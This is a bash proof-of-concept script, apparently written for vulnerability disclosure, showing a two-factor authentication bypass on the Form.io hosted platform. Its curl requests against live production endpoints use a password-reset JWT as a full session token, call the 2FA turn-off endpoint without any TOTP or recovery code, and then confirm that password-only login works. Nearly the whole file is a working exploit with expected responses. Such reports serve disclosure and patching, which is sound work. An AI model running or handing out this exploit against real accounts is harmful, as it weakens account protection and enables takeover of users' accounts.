#!/usr/bin/env bash
# Form.io hosted platform — 2FA bypass via password-reset session token
# Prereqs: account with TOTP 2FA enabled, and the JWT from a password-reset email.
# Usage: EMAIL=... PASSWORD=... RESET_JWT=... ./poc.sh
set -euo pipefail

EMAIL="${EMAIL:-contact@hexasentra.com}"
PASSWORD="${PASSWORD:-NewPass111!}"
RESET_JWT="${RESET_JWT:-}"

line() { printf '\n=== %s ===\n' "$*"; }

line "1. Password login while 2FA is enabled"
curl -s -X POST https://formio.form.io/user/login/submission \
  -H 'Content-Type: application/json' \
  -d "{\"data\":{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\"}}"
# expect: {"isTwoFactorAuthenticationRequired":true}

line "2. Obtain the reset JWT"
echo "Request a reset in the portal (Forgot password) or:"
echo "  POST https://formio.form.io/sendpasswordreset/submission (email + captcha)"
echo "Open the email link https://portal.form.io/?token=<JWT>#/resetpass and export it:"
echo "  export RESET_JWT='eyJ...'"

if [ -z "$RESET_JWT" ]; then
  echo "RESET_JWT not set; skipping steps 3-4."
  exit 0
fi

line "3. Reset JWT is accepted as a full session (no 2FA code)"
curl -s https://api.form.io/current -H "x-jwt-token: $RESET_JWT"
# expect: full user document, not {"isTwoFactorAuthenticationRequired":true}

line "4. Reset JWT disables 2FA (no TOTP / recovery code)"
curl -s -X POST https://formio.form.io/2fa/turn-off \
  -H "x-jwt-token: $RESET_JWT" -H 'Content-Type: application/json' -d '{}'
# expect: {"success":true}

line "5. Password-only login now succeeds"
curl -s -X POST https://formio.form.io/user/login/submission \
  -H 'Content-Type: application/json' \
  -d "{\"data\":{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\"}}"
# expect: full user document; 2FA no longer required
